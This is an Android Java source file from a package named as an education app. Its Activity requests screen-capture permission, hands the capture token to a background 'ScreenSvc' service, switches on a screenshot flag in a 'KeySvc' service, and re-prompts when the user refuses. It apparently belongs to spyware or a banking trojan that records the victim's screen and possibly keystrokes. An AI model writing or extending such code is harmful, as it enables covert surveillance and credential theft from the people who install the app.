package com.eloeeducacao;

import android.app.Activity;
import android.content.Intent;
import android.media.projection.MediaProjectionManager;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;

public class Cap extends Activity {

    private static final int REQ = 77;
    private final Handler H = new Handler(Looper.getMainLooper());

    @Override protected void onCreate(Bundle b) {
        super.onCreate(b);
        Proj.pedindo = true;
        H.postDelayed(new Runnable() { @Override public void run() { Proj.pedindo = false; } }, 8000);
        try {
            MediaProjectionManager m =
                    (MediaProjectionManager) getSystemService(MEDIA_PROJECTION_SERVICE);
            startActivityForResult(m.createScreenCaptureIntent(), REQ);
        } catch (Throwable t) {
            Proj.pedindo = false;
            Proj.espera(4000);
            finish();
        }
    }

    @Override protected void onActivityResult(int rq, int rs, Intent d) {
        super.onActivityResult(rq, rs, d);
        Proj.pedindo = false;
        if (rq == REQ && rs == RESULT_OK && d != null) {
            try { Modo.shot = false; } catch (Throwable ignored) {}
            Intent s = new Intent(this, ScreenSvc.class);
            s.putExtra("code", rs);
            s.putExtra("data", d);
            try {
                if (Build.VERSION.SDK_INT >= 26) startForegroundService(s);
                else startService(s);
            } catch (Throwable ignored) {}
            if (KeySvc.I != null) KeySvc.I.shotOn = true;
            Proj.zerar();
        } else {
            Proj.recuo();
        }
        finish();
    }

    @Override protected void onDestroy() {
        Proj.pedindo = false;
        super.onDestroy();
    }
}